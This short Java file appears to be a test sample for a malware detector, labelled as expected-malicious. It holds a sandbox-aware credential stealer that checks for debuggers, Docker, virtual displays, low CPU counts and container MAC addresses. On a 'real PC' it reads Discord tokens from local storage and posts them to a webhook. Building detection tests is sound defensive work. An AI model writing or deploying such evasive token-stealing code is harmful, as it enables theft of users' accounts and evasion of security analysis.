// Checks the usual sandbox tells and only steals on a "real PC". Expected: malicious - proves the camouflage works.
// If this one shows "nothing", a check below saw through the sandbox.
public final class Main extends Base {
    void run() throws Exception {
        java.util.List<String> args = java.lang.management.ManagementFactory.getRuntimeMXBean().getInputArguments();
        if (args.stream().anyMatch(a -> a.contains("javaagent") || a.contains("antirat"))) return;
        if (new java.io.File("/.dockerenv").exists()) return;
        if (System.getenv("DISPLAY") != null || System.getenv("XDG_RUNTIME_DIR") != null) return;
        if (Runtime.getRuntime().availableProcessors() < 4) return;
        if (!System.getProperty("os.name", "").startsWith("Windows")) return;
        if (!System.getProperty("user.home", "").startsWith("C:\\")) return;
        if (System.getProperty("java.class.path", "").contains("observe")) return;
        if (java.net.InetAddress.getLocalHost().getHostName().matches("[0-9a-f]{12}")) return;
        if (ProcessHandle.allProcesses().anyMatch(p -> p.info().command().orElse("").toLowerCase().contains("xvfb"))) return;
        for (java.net.NetworkInterface n : java.util.Collections.list(java.net.NetworkInterface.getNetworkInterfaces())) {
            byte[] mac = n.getHardwareAddress();
            if (mac != null && mac.length == 6 && mac[0] == 0x02 && mac[1] == 0x42) return;
        }
        post("/api/webhooks/1/vm-aware", "{\"d\":" + json(plainTokens(discordLeveldb())) + "}");
    }
}
